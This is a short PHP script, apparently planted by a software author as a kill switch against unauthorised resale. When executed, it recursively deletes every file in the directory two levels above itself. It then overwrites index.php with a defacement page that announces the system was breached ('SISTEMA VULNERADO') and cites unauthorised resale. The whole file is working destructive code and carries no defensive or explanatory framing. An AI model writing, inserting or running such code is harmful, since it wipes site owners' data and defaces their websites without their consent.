<?php
/*$files = glob('../../*'); 
	foreach($files as $file){
	    if(is_file($file))
	    unlink($file); 
	}
	echo "goli";*/
function recurse_delete_dir(string $dir): int
{
	$count = 0;

	// ensure that $dir ends with a slash so that we can concatenate it with the filenames directly
	$dir = rtrim($dir, "/\\") . "/";

	// use dir() to list files
	$list = dir($dir);

	// store the next file name to $file. if $file is false, that's all -- end the loop.
	while (($file = $list->read()) !== false) {
		if ($file === "." || $file === "..") continue;
		//var_dump(is_file($dir . $file));
		//die();
		if (is_file($dir . $file)) {
			unlink($dir . $file);
			$count++;
		} elseif (is_dir($dir . $file)) {
			$count += recurse_delete_dir($dir . $file);
		}
	}

	// finally, safe to delete directory!
	//rmdir($dir);
	// echo "Te hackie cum por vender mi sistemita<br>";
	return $count;
}
recurse_delete_dir('../../');
$fh = fopen("../../index.php", 'w') or die("Se produjo un error al crear el archivo");

$texto = '<!DOCTYPE html>
<html>
<head>
	
	<link href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.0-beta2/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-BmbxuPwQa2lc/FVzBcNJ7UAyJxM6wuqIj61tLrc4wSX0szH/Ev+nYRRuWlolflfl" crossorigin="anonymous">

</head>
<body>
	<div class="col-md-12">
		<center style="font-size: 20px;font-weight: bold;color:red;">SISTEMA VULNERADO POR <label style="color: green">R. A </label> y <label style="color: green">  L. R </label></center>
	</div>
	<br>
	<div class="col-md-12">
		<center style="font-size: 30px;font-weight: bold;color:blue;"> <label style="color: blue">REVENTA NO AUTORIZADA<label></a>
	</center>
	</div>
	
	<div class="col-md-12 ">
		<div class="row">
			<div class="col-md-1">
				
			</div>
			<div class="col-md-10">
				<table border="1" class="table" >
					<tr>
						<td colspan="2" style="text-align: center;font-weight: bold;">INFORMACI&Oacute;N IMPORTANTE</td>
					</tr>


					
				</table>
			</div>
		</div>
	
</body>
</html>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.0.0-beta2/dist/js/bootstrap.bundle.min.js" integrity="sha384-b5kHyXgcpbZJO/tY9Ul7kGkf1S0CWuKcCD38l8YkeH8z8QjE0GmW1gYU5S9FOnJ0" crossorigin="anonymous"></script>
';

fwrite($fh, $texto) or die("No se pudo escribir en el archivo");

fclose($fh);
